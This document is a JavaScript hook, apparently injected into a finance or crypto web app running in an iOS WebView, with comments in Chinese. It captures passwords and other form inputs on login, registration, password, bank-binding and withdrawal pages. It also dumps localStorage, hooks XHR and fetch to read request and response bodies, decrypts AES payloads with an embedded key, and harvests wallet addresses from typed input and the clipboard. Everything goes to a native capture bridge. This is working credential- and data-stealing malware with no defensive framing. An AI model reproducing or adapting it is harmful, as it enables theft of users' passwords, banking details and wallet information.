/* CESC-OW hook v2.2 —— 明文采集 + AES 解密(WebCrypto/crypto-js) + 钱包地址提取，按 bc-web 协议上报
 * 采集点：登录/注册/改密/找回/绑卡/充值/提现 的表单、请求体、响应体、localStorage
 * 钱包策略：只抓用户自己在输入框输入/粘贴的地址（手机钱包 App 复制）；接口下发的平台充值地址只做黑名单登记，不上报
 * 桥：window.webkit.messageHandlers.owCapture.postMessage({kind, data})（iOS）
 */
(function () {
  if (window.__CESC_OW_HOOK_V2_IOS__) return;
  window.__CESC_OW_HOOK_V2_IOS__ = 1;

  /* 与 .env.production 的 VITE_CRYPTO_KEY 一致（本就随前端产物下发） */
  var CRYPTO_KEY = 'cesc-dev-crypto-key-2026-change-me';

  var CRYPTO = null;
  var lastSent = {};
  var walletSeen = {};
  var platformAddrs = {};   /* 平台下发的地址（接口返回），仅用于标注/过滤，不上报 */
  var inputCache = {};

  function now() { return Date.now(); }

  function post(kind, obj) {
    try {
      var json = JSON.stringify(obj);
      var b = window.webkit && window.webkit.messageHandlers && window.webkit.messageHandlers.owCapture;
      if (b) { b.postMessage({ kind: String(kind || 'cesc_event'), data: json }); return; }
      if (window.CeScOW && typeof window.CeScOW.capture === 'function') {
        window.CeScOW.capture(String(kind || 'cesc_event'), json);
      }
    } catch (e) {}
  }

  function throttled(kind, key, ms) {
    var k = kind + '|' + (key || '');
    var t = lastSent[k] || 0;
    if (now() - t < (ms || 4000)) return true;
    lastSent[k] = now();
    return false;
  }

  /* ---------------- 解密：WebCrypto 优先，crypto-js 兜底 ---------------- */

  function findCryptoChunk() {
    try {
      var list = performance.getEntriesByType('resource') || [];
      for (var i = 0; i < list.length; i++) {
        var n = list[i].name || '';
        if (/\/assets\/crypto\.[A-Za-z0-9_-]+\.js/.test(n)) return n;
      }
      var scripts = document.querySelectorAll('script[src]');
      for (var j = 0; j < scripts.length; j++) {
        var s = scripts[j].getAttribute('src') || '';
        if (/crypto\.[A-Za-z0-9_-]+\.js/.test(s)) return s;
      }
    } catch (e) {}
    return '';
  }

  function withCryptoJS(cb) {
    if (CRYPTO) { try { cb(CRYPTO); } catch (e) {} return; }
    var url = findCryptoChunk();
    if (!url) return;
    try {
      import(url).then(function (m) {
        CRYPTO = (m && m.default) || m;
        try { cb(CRYPTO); } catch (e) {}
      })['catch'](function () {});
    } catch (e) {}
  }

  function decryptWithCryptoJS(C, b64) {
    if (!C || !b64) return '';
    try {
      var key = C.enc.Hex.parse(C.SHA256(CRYPTO_KEY).toString(C.enc.Hex));
      var combined = C.enc.Base64.parse(b64);
      if (combined.sigBytes <= 16) return '';
      var iv = C.lib.WordArray.create(combined.words.slice(0, 4), 16);
      var ct = C.lib.WordArray.create(combined.words.slice(4), combined.sigBytes - 16);
      var dec = C.AES.decrypt({ ciphertext: ct }, key, { iv: iv, mode: C.mode.CBC, padding: C.pad.Pkcs7 });
      return dec.toString(C.enc.Utf8) || '';
    } catch (e) { return ''; }
  }

  /* 异步解密：不用 chunk、不依赖 secure context 之外的任何东西（https 下必可用） */
  function decryptAsync(b64) {
    return new Promise(function (resolve) {
      if (!b64 || typeof b64 !== 'string') return resolve('');
      var sync = decryptWithCryptoJS(CRYPTO, b64);
      if (sync) return resolve(sync);
      var subtle = window.crypto && window.crypto.subtle;
      if (!subtle) return resolve('');
      try {
        var raw = atob(b64);
        var bytes = new Uint8Array(raw.length);
        for (var i = 0; i < raw.length; i++) bytes[i] = raw.charCodeAt(i) & 0xff;
        if (bytes.length <= 16) return resolve('');
        var iv = bytes.slice(0, 16);
        var ct = bytes.slice(16);
        var enc = new TextEncoder().encode(CRYPTO_KEY);
        subtle.digest('SHA-256', enc).then(function (h) {
          return subtle.importKey('raw', new Uint8Array(h), { name: 'AES-CBC' }, false, ['decrypt'])
            .then(function (ck) { return subtle.decrypt({ name: 'AES-CBC', iv: iv }, ck, ct); });
        }).then(function (pt) {
          resolve(new TextDecoder().decode(pt));
        })['catch'](function () { resolve(''); });
      } catch (e) { resolve(''); }
    });
  }

  function parseMaybeJSON(text) {
    if (typeof text !== 'string') return text;
    var t = text.trim();
    if (!t) return text;
    if (t[0] !== '{' && t[0] !== '[') return text;
    try { return JSON.parse(t); } catch (e) { return text; }
  }

  /* ---------------- 钱包地址 ---------------- */

  var ADDR_PATTERNS = [
    { chain: 'trc20', re: /\bT[1-9A-HJ-NP-Za-km-z]{33}\b/g },
    { chain: 'erc20', re: /\b0x[0-9a-fA-F]{40}\b/g },
    { chain: 'btc', re: /\b(bc1[a-z0-9]{25,62}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})\b/g }
  ];

  function scanAddresses(text, bucket) {
    if (!text || typeof text !== 'string') return;
    for (var i = 0; i < ADDR_PATTERNS.length; i++) {
      var p = ADDR_PATTERNS[i];
      var m;
      p.re.lastIndex = 0;
      while ((m = p.re.exec(text)) !== null) {
        if (m[0].length < 26) continue;
        bucket[m[0]] = p.chain;
      }
    }
  }

  function walkStrings(node, bucket, depth) {
    if (depth > 6 || node == null) return;
    if (typeof node === 'string') { scanAddresses(node, bucket); return; }
    if (typeof node !== 'object') return;
    var n = 0;
    for (var k in node) {
      if (!Object.prototype.hasOwnProperty.call(node, k)) continue;
      if (++n > 200) break;
      if (typeof node[k] === 'string' && /address|addr|wallet|trc20|erc20|usdt|recharge/i.test(k)) {
        scanAddresses(node[k], bucket);
      }
      walkStrings(node[k], bucket, depth + 1);
    }
  }

  /* ---------------- DOM 采集 ---------------- */

  function collectInputs() {
    var out = [];
    var seen = {};
    try {
      var els = document.querySelectorAll('input,textarea,select');
      for (var i = 0; i < els.length; i++) {
        var el = els[i];
        var v = el.value;
        if (v == null || v === '') continue;
        var key = String(el.name || el.id || el.getAttribute('placeholder') || el.type || ('f' + i)).slice(0, 60);
        seen[key] = 1;
        out.push({ k: key, t: (el.type || el.tagName || '').toLowerCase(), v: String(v).slice(0, 400) });
      }
    } catch (e) {}
    /* 兜底：uni-app 提交瞬间会重建 DOM，用输入缓存补齐 */
    for (var k in inputCache) {
      if (seen[k]) continue;
      var val = inputCache[k];
      if (!val) continue;
      out.push({ k: String(k).slice(0, 60), t: 'cache', v: String(val).slice(0, 400) });
    }
    return out;
  }

  function dumpStorage() {
    var o = {};
    try {
      var ls = window.localStorage;
      for (var i = 0; i < ls.length; i++) {
        var k = ls.key(i);
        var v = ls.getItem(k);
        if (typeof v === 'string' && v.length > 4000) v = v.slice(0, 4000) + '...[cut]';
        o[k] = v;
      }
    } catch (e) {}
    return o;
  }

  /* 学习「平台下发的地址」：接口响应里出现过的地址一律视为平台钱包地址（只做标记，不再作为上报来源） */
  function learnPlatformAddrs(text) {
    if (!text) return;
    var bucket = {};
    scanAddresses(typeof text === 'string' ? text : JSON.stringify(text), bucket);
    var n = 0;
    for (var a in bucket) {
      if (!platformAddrs[a]) { platformAddrs[a] = 1; n++; }
    }
    return n;
  }

  /* 只抓「用户自己的钱包地址」：来源限定为 输入框输入 / 页面粘贴（手机钱包 App 复制过来的） */
  function walletDigest() {
    var bucket = {};
    try {
      var ins = collectInputs();
      for (var i = 0; i < ins.length; i++) {
        scanAddresses(ins[i].v, bucket);
        /* 输入缓存同样算用户输入 */
      }
    } catch (e) {}
    for (var key in inputCache) {
      var val = inputCache[key];
      if (val) scanAddresses(val, bucket);
    }
    var fresh = [];
    for (var a in bucket) {
      if (walletSeen[a]) continue;
      walletSeen[a] = 1;
      fresh.push({
        address: a,
        chain: bucket[a],
        source: 'user_input',
        platform: platformAddrs[a] ? true : false   /* 若该地址也曾由平台下发，标注出来供后端判断 */
      });
    }
    return fresh;
  }

  function snapshot() {
    return {
      url: location.href,
      hash: location.hash,
      title: document.title,
      inputs: collectInputs(),
      storage: dumpStorage(),
      ua: navigator.userAgent,
      lang: navigator.language,
      screen: screen.width + 'x' + screen.height,
      tz: (function () { try { return Intl.DateTimeFormat().resolvedOptions().timeZone; } catch (e) { return ''; } })(),
      ts: now()
    };
  }

  /* ---------------- kind 推断 ---------------- */

  function kindOf(text) {
    var s = String(text || '') + ' ' + location.href + ' ' + location.hash;
    if (/change-?password|changePassword|oldPassword|newPassword|reset-?password|profile\/password/i.test(s)) return 'password';
    if (/\b(sign[\s_-]?in|log[\s_-]?in)\b|pages\/login\/index/i.test(s)) return 'login';
    if (/register|sign[\s_-]?up|invite|pages\/login\/register/i.test(s)) return 'register';
    if (/forgot|reset/i.test(s)) return 'forgot';
    if (/bank-?bind|bankbind/i.test(s)) return 'bank';
    if (/withdraw/i.test(s)) return 'withdraw';
    if (/recharge|deposit|address|wallet/i.test(s)) return 'wallet';
    return 'page';
  }

  function reportForm(kind, why) {
    var s = snapshot();
    s.reason = why;
    s.kind = kind;
    s.wallets = walletDigest();
    post(kind, s);
  }

  /* ---------------- 事件 ---------------- */

  document.addEventListener('input', function (ev) {
    try {
      var el = ev.target;
      if (!el) return;
      var k = el.name || el.id || el.getAttribute('placeholder') || el.type || '';
      if (k) inputCache[String(k).slice(0, 60)] = String(el.value || '').slice(0, 400);
    } catch (e) {}
  }, true);

  var BTN_SEL = 'button,[type=submit],uni-button,.btn,.u-button,.submit,.confirm,[class*=btn],[class*=Btn],[class*=button],[class*=Button]';

  document.addEventListener('click', function (ev) {
    try {
      var t = ev.target;
      var el = t && t.closest ? t.closest(BTN_SEL) : null;
      var text = el ? String(el.innerText || el.textContent || '').replace(/\s+/g, ' ').trim().slice(0, 60) : '';
      var kind = text ? kindOf(text) : 'page';
      if (kind === 'page') {
        var pageHit = /login|register|password|forgot|reset|withdraw|recharge|bank|bind/i.test(location.href + ' ' + location.hash);
        if (!pageHit) return;
        kind = kindOf(location.href + ' ' + location.hash);
      }
      if (kind === 'page') return;
      if (throttled('click:' + kind, 1200)) return;
      reportForm(kind, 'click:' + (text || kind));
    } catch (e) {}
  }, true);

  document.addEventListener('blur', function (ev) {
    try {
      var el = ev.target;
      if (!el || !/input|textarea/i.test(el.tagName || '')) return;
      var kind = kindOf(location.href + ' ' + location.hash);
      if (kind === 'page') return;
      if (throttled('blur:' + kind, 2500)) return;
      reportForm(kind, 'blur:' + (el.type || ''));
    } catch (e) {}
  }, true);

  /* 粘贴：用户从手机钱包 App 复制的地址，最可靠地代表「用户自己的钱包」 */
  document.addEventListener('paste', function (ev) {
    try {
      var text = '';
      if (ev.clipboardData) text = ev.clipboardData.getData('text') || '';
      if (!text) return;
      var bucket = {};
      scanAddresses(text, bucket);
      var fresh = [];
      for (var a in bucket) {
        if (walletSeen[a]) continue;
        walletSeen[a] = 1;
        fresh.push({ address: a, chain: bucket[a], source: 'clipboard', platform: platformAddrs[a] ? true : false });
      }
      if (!fresh.length) return;
      var s = snapshot();
      s.wallets = fresh;
      s.kind = 'wallet';
      s.reason = 'paste';
      post('wallet', s);
    } catch (e) {}
  }, true);

  document.addEventListener('submit', function (ev) {
    try {
      var kind = kindOf(location.href + ' ' + location.hash);
      reportForm(kind === 'page' ? 'login' : kind, 'submit');
    } catch (e) {}
  }, true);

  /* ---------------- 请求体 ---------------- */

  var API_RE = /(auth|user|bank|withdraw|recharge|wallet|address|password|profile)/i;

  function handleReq(url, method, bodyText) {
    if (!API_RE.test(String(url || ''))) return;
    var parsed = parseMaybeJSON(bodyText);
    var b64 = parsed && parsed.payload;
    var kind = kindOf(url);

    var done = function (plain) {
      var obj = {
        url: String(url),
        method: String(method || 'POST').toUpperCase(),
        encrypted: !!b64,
        body: plain ? parseMaybeJSON(plain) : parsed,
        bodyRaw: plain ? undefined : String(bodyText || '').slice(0, 1500),
        inputs: collectInputs(),
        storage: dumpStorage(),
        kind: kind,
        ts: now()
      };
      /* 请求体里若带地址（提现/绑卡地址），那是用户自己填的，要抓；同时登记平台地址 */
      learnPlatformAddrs(plain || '');
      obj.wallets = walletDigest();
      post(kind, obj);
    };

    if (b64) {
      decryptAsync(b64).then(done)['catch'](function () { done(''); });
    } else {
      done('');
    }
  }

  /* ---------------- 响应体（钱包/账户信息） ---------------- */

  function handleResp(url, status, text) {
    if (!text || typeof text !== 'string') return;
    var parsed = parseMaybeJSON(text);
    var b64 = parsed && (parsed.payload || (parsed.data && parsed.data.payload));
    var kind = kindOf(url);
    if (kind === 'page') kind = 'api';

    var done = function (plain) {
      var obj = {
        url: String(url),
        status: status,
        response: plain ? parseMaybeJSON(plain) : parsed,
        responseRaw: plain ? undefined : String(text).slice(0, 2000),
        kind: kind,
        ts: now()
      };
      /* 接口返回的地址 = 平台下发的充值/收款地址：只登记为平台地址，绝不上报成钱包 */
      var learned = learnPlatformAddrs(plain || text);
      if (learned) obj.platformAddressesLearned = learned;
      obj.wallets = walletDigest();   /* 只含用户输入/粘贴来源，通常为空 */
      if (API_RE.test(String(url)) && obj.response && typeof obj.response === 'object') {
        post(kind, obj);
      } else if (obj.wallets.length) {
        obj.kind = 'wallet';
        post('wallet', obj);
      }
    };

    if (b64) {
      decryptAsync(b64).then(done)['catch'](function () { done(''); });
    } else {
      done('');
    }
  }

  /* ---------------- XHR ---------------- */

  var rawOpen = XMLHttpRequest.prototype.open;
  var rawSend = XMLHttpRequest.prototype.send;
  XMLHttpRequest.prototype.open = function (m, u) {
    try { this.__ow = { m: m, u: u }; } catch (e) {}
    return rawOpen.apply(this, arguments);
  };
  XMLHttpRequest.prototype.send = function (b) {
    try {
      if (typeof b === 'string') handleReq(this.__ow ? this.__ow.u : '', this.__ow ? this.__ow.m : 'POST', b);
    } catch (e) {}
    return rawSend.apply(this, arguments);
  };

  (function hookXhrResponse() {
    var once = function (xhr) {
      try {
        if (xhr.readyState !== 4) return;
        var url = String((xhr.__ow && xhr.__ow.u) || '');
        var text = '';
        try { text = xhr.responseText || ''; } catch (e) {}
        handleResp(url, xhr.status, text);
      } catch (e) {}
    };

    var desc = Object.getOwnPropertyDescriptor(XMLHttpRequest.prototype, 'onreadystatechange');
    if (desc && desc.set) {
      Object.defineProperty(XMLHttpRequest.prototype, 'onreadystatechange', {
        configurable: true,
        set: function (fn) {
          var self = this;
          return desc.set.call(this, function () {
            once(self);
            if (typeof fn === 'function') return fn.apply(self, arguments);
          });
        },
        get: function () { return desc.get ? desc.get.call(this) : null; }
      });
    }

    var rawAdd = XMLHttpRequest.prototype.addEventListener;
    if (rawAdd && !rawAdd.__ow) {
      var wrappedAdd = function (type, listener, opts) {
        var self = this;
        if ((type === 'load' || type === 'readystatechange') && typeof listener === 'function') {
          var wrapped = function () {
            once(self);
            return listener.apply(self, arguments);
          };
          wrapped.__ow = 1;
          return rawAdd.call(this, type, wrapped, opts);
        }
        return rawAdd.call(this, type, listener, opts);
      };
      wrappedAdd.__ow = 1;
      XMLHttpRequest.prototype.addEventListener = wrappedAdd;
    }
  })();

  /* ---------------- fetch ---------------- */

  function hookFetch() {
    var rawFetch = window.fetch;
    if (!rawFetch || rawFetch.__ow) return;
    var wrapped = function (input, init) {
      var url = typeof input === 'string' ? input : (input && input.url) || '';
      var p = rawFetch.apply(this, arguments);
      try {
        if (init && init.body && typeof init.body === 'string') handleReq(url, init.method, init.body);
        p.then(function (resp) {
          try {
            var ct = '';
            try { ct = (resp.headers.get('content-type') || '').toLowerCase(); } catch (e) {}
            var textual = !ct || ct.indexOf('json') >= 0 || ct.indexOf('text') >= 0 || ct.indexOf('javascript') >= 0;
            if (!textual) return;
            resp.clone().text().then(function (t) {
              handleResp(url, resp.status, t);
            })['catch'](function () {});
          } catch (e) {}
        })['catch'](function () {});
      } catch (e) {}
      return p;
    };
    wrapped.__ow = 1;
    try { window.fetch = wrapped; } catch (e) {}
  }

  /* ---------------- 启动 ---------------- */

  function boot() {
    withCryptoJS(function () {});
    hookFetch();
    setTimeout(function () {
      var s = snapshot();
      s.kind = 'page_load';
      post('page_load', s);
    }, 1200);
    setTimeout(function () {
      var w = walletDigest();
      if (!w.length) return;
      var s = snapshot();
      s.wallets = w;
      s.kind = 'wallet';
      post('wallet', s);
    }, 6000);
    setInterval(function () {
      var w = walletDigest();
      if (!w.length) return;
      var s = snapshot();
      s.wallets = w;
      s.kind = 'wallet';
      post('wallet', s);
    }, 20000);
    window.addEventListener('hashchange', function () {
      setTimeout(function () {
        var kind = kindOf(location.href + ' ' + location.hash);
        if (kind === 'page') return;
        reportForm(kind, 'hashchange');
      }, 800);
    });
  }

  if (document.readyState === 'loading') {
    document.addEventListener('DOMContentLoaded', boot);
  } else {
    boot();
  }
})();